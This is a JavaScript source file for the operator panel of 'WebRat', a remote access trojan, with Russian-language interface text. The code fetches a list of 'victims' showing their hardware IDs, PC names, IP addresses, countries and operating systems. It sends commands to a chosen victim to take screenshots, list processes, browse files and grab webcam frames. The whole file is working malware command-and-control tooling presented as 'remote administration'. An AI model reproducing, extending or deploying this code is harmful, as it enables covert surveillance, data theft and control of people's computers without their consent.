document.addEventListener('DOMContentLoaded', () => {
  const container = document.getElementById('tableContainer');
  const menuMain = document.getElementById('menuMain');
  const menuClient = document.getElementById('menuClient');

  let currentTab = 'webrat';
  let currentClientHwid = null;
  let filter = 'all';
  let pollTimer = null;

  document.querySelectorAll('#menuMain .lefe-item-wrapper, .bottom-account-wrapper').forEach(item => {
    item.addEventListener('click', () => {
      const tab = item.dataset.tab;
      if (!tab) return;
      setActiveMain(item);
      switchTab(tab);
    });
  });

  menuClient.querySelectorAll('.lefe-item-wrapper').forEach(item => {
    item.addEventListener('click', () => {
      const action = item.dataset.clientAction;
      menuClient.querySelectorAll('.lefe-item-wrapper').forEach(x => x.classList.remove('active'));
      item.classList.add('active');
      if (action === 'back') backToMain();
      else renderClientSection(action);
    });
  });

  function setActiveMain(el) {
    document.querySelectorAll('#menuMain .lefe-item-wrapper, .bottom-account-wrapper').forEach(x => x.classList.remove('active'));
    el.classList.add('active');
  }

  function switchTab(tab) {
    currentTab = tab;
    currentClientHwid = null;
    stopPolling();
    if (tab === 'webrat') renderWebRatPage();
    else if (tab === 'userlist') { renderUserList(); startPolling(); }
    else renderPlaceholder(tab);
  }

  function startPolling() {
    stopPolling();
    fetchVictims();
    pollTimer = setInterval(fetchVictims, 3000);
  }
  function stopPolling() { if (pollTimer) { clearInterval(pollTimer); pollTimer = null; } }

  function renderWebRatPage() {
    container.innerHTML = `
      <div class="page-placeholder">
        <h1>WebRat</h1>
        <div class="author">Сделал: <b>dodo_paca</b></div>
        <div style="max-width:600px;text-align:center;margin-top:20px;line-height:1.6;color:#bbb;">
          WebRat — панель управления для удалённого мониторинга и администрирования.
          Выберите раздел «User list» слева, чтобы увидеть подключённых клиентов.
        </div>
      </div>
    `;
  }

  function renderPlaceholder(name) {
    container.innerHTML = `<div class="page-placeholder"><h1>${name}</h1><div>В разработке…</div></div>`;
  }

  function renderUserList() {
    container.innerHTML = `
      <div class="filter-bar" id="filterBar">
        <button class="filter-btn active" data-filter="all">All</button>
        <button class="filter-btn" data-filter="online">Online</button>
        <button class="filter-btn" data-filter="offline">Offline</button>
      </div>
      <div id="tableWrap"></div>
    `;
    document.querySelectorAll('.filter-btn').forEach(btn => {
      btn.addEventListener('click', () => {
        filter = btn.dataset.filter;
        document.querySelectorAll('.filter-btn').forEach(b => b.classList.remove('active'));
        btn.classList.add('active');
        fetchVictims();
      });
    });
    fetchVictims();
  }

  async function fetchVictims() {
    if (currentTab !== 'userlist') return;
    let data = [];
    try {
      const r = await fetch('/api/victims');
      data = await r.json();
    } catch (e) { console.error(e); }

    const filtered = data.filter(v => {
      if (filter === 'all') return true;
      return (v.status || 'online') === filter;
    });

    const tableWrap = document.getElementById('tableWrap');
    if (!tableWrap) return;

    const rows = filtered.map(v => {
      const statusClass = (v.status || 'online') === 'online' ? 'online' : 'offline';
      const flag = v.countryCode
        ? `<img class="flag" src="https://flagcdn.com/24x18/${v.countryCode}.png" alt="">`
        : '';
      const hwid = v.hwid || v.uid || 'N/A';
      return `
        <tr class="user-row" data-hwid="${hwid}">
          <td><span class="pc-status ${statusClass}">
            <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2">
              <rect x="2" y="3" width="20" height="14" rx="2"/>
              <path d="M8 21h8M12 17v4"/>
            </svg>
          </span></td>
          <td>${hwid}</td>
          <td>${v.pcName}</td>
          <td>${v.ip}</td>
          <td>${flag}${v.country || 'N/A'}</td>
          <td>${v.os}</td>
          <td>Just now</td>
        </tr>
      `;
    }).join('');

    tableWrap.innerHTML = `
      <table class="user-list-table">
        <thead>
          <tr>
            <th></th><th>HWID</th><th>PC Name</th><th>IP Address</th>
            <th>Country</th><th>OS</th><th>Last Online</th>
          </tr>
        </thead>
        <tbody>
          ${rows || `<tr><td colspan="7" style="text-align:center;color:#888;">Нет клиентов</td></tr>`}
        </tbody>
      </table>
    `;

    tableWrap.querySelectorAll('.user-row').forEach(tr => {
      tr.addEventListener('click', () => openClientMenu(tr.dataset.hwid));
    });
  }

  function openClientMenu(hwid) {
    currentClientHwid = hwid;
    menuMain.style.display = 'none';
    menuClient.style.display = 'flex';
    menuClient.style.flexDirection = 'column';
    menuClient.style.gap = '5px';
    menuClient.querySelectorAll('.lefe-item-wrapper').forEach(x => x.classList.remove('active'));
    menuClient.querySelector('[data-client-action="back"]').classList.add('active');
    container.innerHTML = `<div class="page-placeholder"><h1>${hwid}</h1><div>Выберите действие слева</div></div>`;
  }

  function backToMain() {
    currentClientHwid = null;
    menuClient.style.display = 'none';
    menuMain.style.display = 'flex';
    menuMain.style.flexDirection = 'column';
    menuMain.style.gap = '5px';
    switchTab('userlist');
  }

  // --- Разделы клиента ---
  function renderClientSection(action) {
    const names = {
      remote: 'Remote desktop',
      processes: 'Processes',
      files: 'File manager',
      webcam: 'Webcam'
    };
    const title = names[action] || action;
    if (action === 'remote') {
      container.innerHTML = `
        <div class="command-panel">
          <h2>${title}</h2>
          <div>Клиент: ${currentClientHwid}</div>
          <button id="takeShotBtn">Сделать скриншот</button>
          <div class="result-box" id="shotResult">Нажмите кнопку, чтобы запросить скриншот…</div>
        </div>
      `;
      document.getElementById('takeShotBtn').addEventListener('click', () => sendCommand(action, ''));
      pollResult(action);
    } else if (action === 'processes') {
      container.innerHTML = `
        <div class="command-panel">
          <h2>${title}</h2>
          <div>Клиент: ${currentClientHwid}</div>
          <button id="refreshProc">Обновить список процессов</button>
          <div class="result-box" id="procResult">Ожидание…</div>
        </div>
      `;
      document.getElementById('refreshProc').addEventListener('click', () => sendCommand(action, ''));
      pollResult(action);
    } else if (action === 'files') {
      container.innerHTML = `
        <div class="command-panel">
          <h2>${title}</h2>
          <div>Клиент: ${currentClientHwid}</div>
          <input id="pathInput" placeholder="C:\\Users\\..." style="width:100%;padding:8px;background:#111;color:#eee;border:1px solid #333;border-radius:4px;">
          <button id="listFilesBtn" style="margin-top:10px;">Показать файлы</button>
          <div class="result-box" id="fileResult">Укажите путь и нажмите кнопку</div>
        </div>
      `;
      document.getElementById('listFilesBtn').addEventListener('click', () => {
        const p = document.getElementById('pathInput').value;
        sendCommand(action, p);
      });
      pollResult(action);
    } else if (action === 'webcam') {
      container.innerHTML = `
        <div class="command-panel">
          <h2>${title}</h2>
          <div>Клиент: ${currentClientHwid}</div>
          <button id="webcamBtn">Получить кадр</button>
          <div class="result-box" id="webcamResult">В разработке…</div>
        </div>
      `;
      document.getElementById('webcamBtn').addEventListener('click', () => sendCommand(action, ''));
      pollResult(action);
    }
  }

  async function sendCommand(cmd, payload) {
    if (!currentClientHwid) return;
    await fetch('/api/command', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ hwid: currentClientHwid, cmd, payload })
    });
  }

  async function pollResult(cmd) {
    if (!currentClientHwid) return;
    const r = await fetch(`/api/command/${encodeURIComponent(currentClientHwid)}/${cmd}`);
    const list = await r.json();
    if (list.length === 0) return;
    const last = list[list.length - 1];
    const res = document.getElementById(
      cmd === 'remote' ? 'shotResult' :
      cmd === 'processes' ? 'procResult' :
      cmd === 'files' ? 'fileResult' :
      'webcamResult'
    );
    if (res) {
      if (cmd === 'remote') {
        res.innerHTML = `<img src="data:image/bmp;base64,${last.result}" style="max-width:100%;border-radius:4px;">`;
      } else if (cmd === 'files') {
        res.textContent = last.result;
      } else {
        res.textContent = last.result;
      }
    }
    setTimeout(() => pollResult(cmd), 5000);
  }

  switchTab('webrat');
});
